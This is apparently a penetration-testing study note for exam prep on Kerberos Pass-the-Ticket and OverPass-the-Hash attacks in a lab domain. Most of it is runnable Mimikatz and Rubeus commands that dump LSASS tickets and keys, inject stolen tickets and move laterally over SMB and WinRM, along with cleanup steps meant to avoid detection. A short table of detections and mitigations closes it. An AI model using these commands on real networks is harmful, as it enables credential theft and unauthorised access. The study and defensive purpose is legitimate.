# 🎟️ 14_Pass_The_Ticket
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

🔄 00_Credential_Workflow

> [!TLDR]
> **WHEN:** You have local administrator access to a domain-joined Windows machine and need to impersonate a user to access network resources without their plaintext password.
>
> **FLOW:** DUMP LSASS → EXTRACT TICKETS (.kirbi/Base64) OR KEYS (AES256/RC4) → IMPORT TICKET (PtT) OR REQUEST TGT (PtK) → ACCESS RESOURCE (SMB/WinRM)
>
> **PRIMARY CHECKS:** `mimikatz sekurlsa::tickets`, `Rubeus.exe dump`, `Rubeus.exe asktgt /ptt`, `kerberos::ptt`
>
> **GOAL:** Leverage stolen Kerberos tickets or extracted encryption keys to authenticate to domain resources, enabling seamless, hash-less lateral movement.

---

## 🎯 OBJECTIVE

Exploit the Kerberos authentication protocol by hijacking valid Ticket Granting Tickets (TGTs) or using extracted Kerberos keys to forge new ones. This bypasses the need for plaintext passwords or NTLM hashes, allowing attackers to access file shares, execute remote commands, and move laterally while blending in with legitimate Kerberos traffic.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Rubeus: Dump all tickets in Base64 format (no disk artifacts)
Rubeus.exe dump /nowrap

# Mimikatz: Export all tickets to .kirbi files on disk
mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" "exit"
```

## Manual

### Ticket & Key Identification
```cmd
# Mimikatz: Extract all Kerberos encryption keys from LSASS
mimikatz.exe "privilege::debug" "sekurlsa::ekeys" "exit"

# Look for key types:
# - aes256_hmac (Modern, preferred, stealthier)
# - rc4_hmac_nt (Legacy NTLM hash, may trigger downgrade alerts)
```

> [!CHECK]  
> **Look for:**
> - **User TGTs:** Files ending in `username@krbtgt-DOMAIN.local.kirbi`.
> - **Computer TGTs:** Files ending in `COMPUTER$@krbtgt-DOMAIN.local.kirbi` (ignore for user impersonation).
> - **Active Sessions:** Users currently logged in via RDP, WinRM, or interactive console.

---

# 🧭 02 — DECISION TREE

```text
                     LOCAL ADMIN ACCESS ACHIEVED
                          │
                          ▼
                 Can we access LSASS?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Dump Tickets/Keys  Check for cached 
              (Mimikatz/Rubeus)  .kirbi files on disk
                    │           │
                    └─────┬─────┘
                          ▼
                 What do we have?
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
    Valid .kirbi   Base64 Ticket   AES256/RC4 Key
    File           String          (No valid TGT)
        │           │           │
        ▼           ▼           ▼
   Mimikatz     Rubeus ptt   OverPass the Hash
   kerberos::   /ticket:     (Rubeus asktgt /ptt 
   ptt file                    or Mimikatz pth)
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
         Test SMB Access   Test WinRM (Enter-PSSession)
              │           │
              └─────┬─────┘
                    ▼
              Lateral Movement Achieved
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Pass the Ticket (PtT) via Mimikatz

> [!WHEN]  
> You have exported `.kirbi` files to disk and want to inject them into your current session.

### EXPLOIT
```cmd
# 1. Launch Mimikatz with debug privileges
mimikatz.exe
privilege::debug

# 2. Import the stolen TGT into the current session
kerberos::ptt "C:\path\to\[0;461ec]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi"

# 3. Verify injection
kerberos::list

# 4. Test access to target resource
dir \\DC01.inlanefreight.htb\c$
```

---

## Attack Vector 2 — Pass the Ticket (PtT) via Rubeus

> [!WHEN]  
> You want to avoid writing `.kirbi` files to disk by using Base64-encoded tickets.

### EXPLOIT
```cmd
# 1. Dump tickets and copy the Base64 string for the target user
Rubeus.exe dump /nowrap

# 2. Import the Base64 ticket directly into the current session
Rubeus.exe ptt /ticket:doIE1jCCBNKgAwIBBaEDAgEWooID+TCCA...

# 3. Test access
dir \\DC01.inlanefreight.htb\john
```

---

## Attack Vector 3 — OverPass the Hash (Pass the Key)

> [!WHEN]  
> No valid TGT is currently cached in LSASS, but you have the user's NTLM hash or AES256 key. This technique *requests* a new TGT using the key, bridging hash-based and ticket-based attacks.

### EXPLOIT (Rubeus - Preferred)
```cmd
# Request TGT using AES256 key and immediately import it (/ptt)
Rubeus.exe asktgt /domain:inlanefreight.htb /user:john /aes256:9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc /ptt

# Fallback: Request TGT using RC4/NTLM hash (may trigger downgrade alerts)
Rubeus.exe asktgt /domain:inlanefreight.htb /user:john /rc4:3f74aa8f08f712f09cd5177b5c1ce50f /ptt
```

### EXPLOIT (Mimikatz)
```cmd
mimikatz.exe
privilege::debug

# Spawn a new cmd.exe process with the TGT injected
sekurlsa::pth /domain:inlanefreight.htb /user:john /ntlm:3f74aa8f08f712f09cd5177b5c1ce50f
```

---

## Attack Vector 4 — PowerShell Remoting with PtT

> [!WHEN]  
> You have imported a TGT and need to establish an interactive PowerShell session on a remote host.

### EXPLOIT (Sequential Import)
```cmd
# 1. Import ticket via Mimikatz
mimikatz.exe "privilege::debug" "kerberos::ptt john_ticket.kirbi" "exit"

# 2. Launch PowerShell from the *same* command prompt session
powershell

# 3. Initiate remote session
Enter-PSSession -ComputerName DC01

# Verify context
[DC01]: PS C:\Users\john\Documents> whoami
inlanefreight\john
```

### EXPLOIT (Rubeus Sacrificial Process)
*Prevents the TGT from being erased when the current process ends.*
```cmd
# 1. Create a sacrificial cmd.exe process (LOGON_TYPE 9)
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
# Note the returned ProcessID (PID) and LUID

# 2. In the NEW cmd window, request and import the TGT
Rubeus.exe asktgt /user:john /domain:inlanefreight.htb /aes256:<KEY> /ptt

# 3. Launch PowerShell and connect
powershell
Enter-PSSession -ComputerName DC01
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify SMB Access
dir \\DC01.inlanefreight.htb\john

# Verify WinRM Access
powershell -c "Enter-PSSession -ComputerName DC01; whoami"
```

> [!SUCCESS]  
> You can access the target file share or establish a remote shell as the impersonated user without providing a password.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kerberos tickets have a limited lifespan (default 10 hours for TGT), but artifacts left behind can trigger detection.

### Action
```cmd
# 1. Delete exported .kirbi files from disk
del C:\path\to\*.kirbi

# 2. Purge tickets from the current session (if needed)
klist purge
# OR via Rubeus: Rubeus.exe purge

# 3. Terminate sacrificial processes (if used)
taskkill /PID <Sacrificial_PID> /F
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PASS THE TICKET WORKFLOW
│
├── 1. Gain Local Admin Access
├── 2. Dump LSASS:
│      ├── Mimikatz: sekurlsa::tickets /export
│      └── Rubeus: dump /nowrap
├── 3. Identify Target: Look for `username@krbtgt-DOMAIN.kirbi`
├── 4. Inject Ticket:
│      ├── Mimikatz: kerberos::ptt file.kirbi
│      └── Rubeus: ptt /ticket:base64_string
├── 5. (Alternative) No TGT? → OverPass the Hash:
│      └── Rubeus: asktgt /user:X /aes256:KEY /ptt
└── 6. Lateral Move: dir \\DC\share OR Enter-PSSession
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Export Tickets (Disk) | `mimikatz "privilege::debug" "sekurlsa::tickets /export" "exit"` |
| Dump Tickets (Memory) | `Rubeus.exe dump /nowrap` |
| Extract Keys | `mimikatz "privilege::debug" "sekurlsa::ekeys" "exit"` |
| PtT (Mimikatz) | `kerberos::ptt "C:\path\to\ticket.kirbi"` |
| PtT (Rubeus) | `Rubeus.exe ptt /ticket:base64_string` |
| OverPass Hash (Rubeus) | `Rubeus.exe asktgt /user:john /domain:DOM /aes256:KEY /ptt` |
| OverPass Hash (Mimikatz)| `sekurlsa::pth /user:john /domain:DOM /ntlm:HASH` |
| Sacrificial Process | `Rubeus.exe createnetonly /program:"cmd.exe" /show` |
| Clear Tickets | `klist purge` or `Rubeus.exe purge` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| LSASS Dumping | Event ID 10 (Sysmon): Process access to `lsass.exe` | Enable Protected Process Light (PPL) for LSASS; Deploy EDR. |
| PtT / PtK | Event ID 4768 (TGT Request), Event ID 4769 (TGS Request) | Monitor for TGT requests outside normal user hours or from unusual source IPs. |
| RC4 Downgrade | Event ID 4769 with "Encryption Type: 0x17" (RC4) | Enforce "Network security: Configure encryption types allowed for Kerberos" to AES256 only. |
| Sacrificial Processes | Event ID 4688: `cmd.exe` or `powershell.exe` spawned with LOGON_TYPE 9 | Monitor for anomalous process creation and network connections from non-interactive sessions. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Pass the Ticket is the ultimate stealth lateral movement technique.** Unlike Pass the Hash, which relies on the legacy NTLM protocol and is heavily monitored, PtT uses native, legitimate Kerberos traffic. **OverPass the Hash** is the critical bridge: if no valid TGT is cached, you can use the user's extracted AES256 key to *request* a fresh, valid TGT from the KDC, effectively turning a static hash into a dynamic, network-ready credential.

> [!TLDR]  
> **1. Dump LSASS → 2. Find User TGT → 3. Inject (PtT) OR Request New TGT with Key (PtK) → 4. Access Resource → 5. Purge & Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🪙 Golden-Ticket]] · [[🤝 14_Delegation]]
